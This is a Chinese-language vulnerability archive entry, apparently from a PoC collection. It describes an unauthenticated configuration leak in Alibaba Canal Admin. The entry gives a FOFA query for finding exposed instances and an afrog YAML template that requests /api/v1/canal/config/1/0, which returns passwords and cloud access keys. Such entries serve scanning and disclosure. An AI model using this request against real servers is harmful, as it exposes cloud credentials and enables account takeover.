---
title: 'alibaba-canal-config-leak: Alibaba Canal config 云密钥信息泄露漏洞'
cve: ''
severity: 高危
type: ''
vendor: 阿里云
product: Alibaba Canal config
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/alibaba-canal-config-leak.yaml
biupoc_url: https://poc.biu.life/ti/JZbPoKCm6EfYBSmXtjGst7dbnWK4HCUj1Hm9S-d0Ll1xXyx--llyeEh3UbtWIXlFWYc0SmkN0mYNufr_RecYs2vCTtb9SDMKQg4qEW42eUjHHtzd_I3MmdDd-A
references:
- https://github.com/hktalent/MyDocs/blob/main/Alibaba-Canal-config-%E4%BA%91%E5%AF%86%E9%92%A5%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://github.com/hktalent/MyDocs/blob/main/Alibaba%20Canal%20config%20%E4%BA%91%E5%AF%86%E9%92%A5%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://avd.aliyun.com/detail?id=AVD-2022-974942
- https://github.com/xinyisleep/pocscan/blob/main/AlibabaCanalconfig%E4%BA%91%E5%AF%86%E9%92%A5%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.py
- https://www.o2oxy.cn/3052.html
- https://www.cnblogs.com/konf/p/15014481.html
- https://avd.aliyun.com/detail?id=AVD-2021-896801
- https://cn-sec.com/archives/1905124.html
- https://blog.51cto.com/u_15127634/3387557
---

# alibaba-canal-config-leak: Alibaba Canal config 云密钥信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JZbPoKCm6EfYBSmXtjGst7dbnWK4HCUj1Hm9S-d0Ll1xXyx--llyeEh3UbtWIXlFWYc0SmkN0mYNufr_RecYs2vCTtb9SDMKQg4qEW42eUjHHtzd_I3MmdDd-A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Alibaba Canal config
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

由于/api/v1/canal/config 未进行权限验证可直接访问，导致账户密码、accessKey、secretKey等一系列敏感信息泄露fofa: title="Canal Admin"

## PoC

```yaml
id: alibaba-canal-config-leak

info:
  name: Alibaba Canal config 云密钥信息泄露漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    由于/api/v1/canal/config 未进行权限验证可直接访问，导致账户密码、accessKey、secretKey等一系列敏感信息泄露
    fofa: title="Canal Admin"
  tags: canal,sqli
  created: 2025/03/21

rules:
  r0:
    request:
      method: GET
      path: /api/v1/canal/config/1/0
    expression: response.status == 200 && response.body.bcontains(b'"code":20000') && response.body.bcontains(b'"name":"canal.properties"')
expression: r0()
```

独立文件：[`pocs/2025/2025_alibaba-canal-config-leak-alibaba-canal-config-云密钥信息泄露漏洞.yaml`](../../pocs/2025/2025_alibaba-canal-config-leak-alibaba-canal-config-云密钥信息泄露漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/alibaba-canal-config-leak.yaml
- https://github.com/hktalent/MyDocs/blob/main/Alibaba-Canal-config-%E4%BA%91%E5%AF%86%E9%92%A5%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://github.com/hktalent/MyDocs/blob/main/Alibaba%20Canal%20config%20%E4%BA%91%E5%AF%86%E9%92%A5%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://avd.aliyun.com/detail?id=AVD-2022-974942
- https://github.com/xinyisleep/pocscan/blob/main/AlibabaCanalconfig%E4%BA%91%E5%AF%86%E9%92%A5%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.py
- https://www.o2oxy.cn/3052.html
- https://www.cnblogs.com/konf/p/15014481.html
- https://avd.aliyun.com/detail?id=AVD-2021-896801
- https://cn-sec.com/archives/1905124.html
- https://blog.51cto.com/u_15127634/3387557
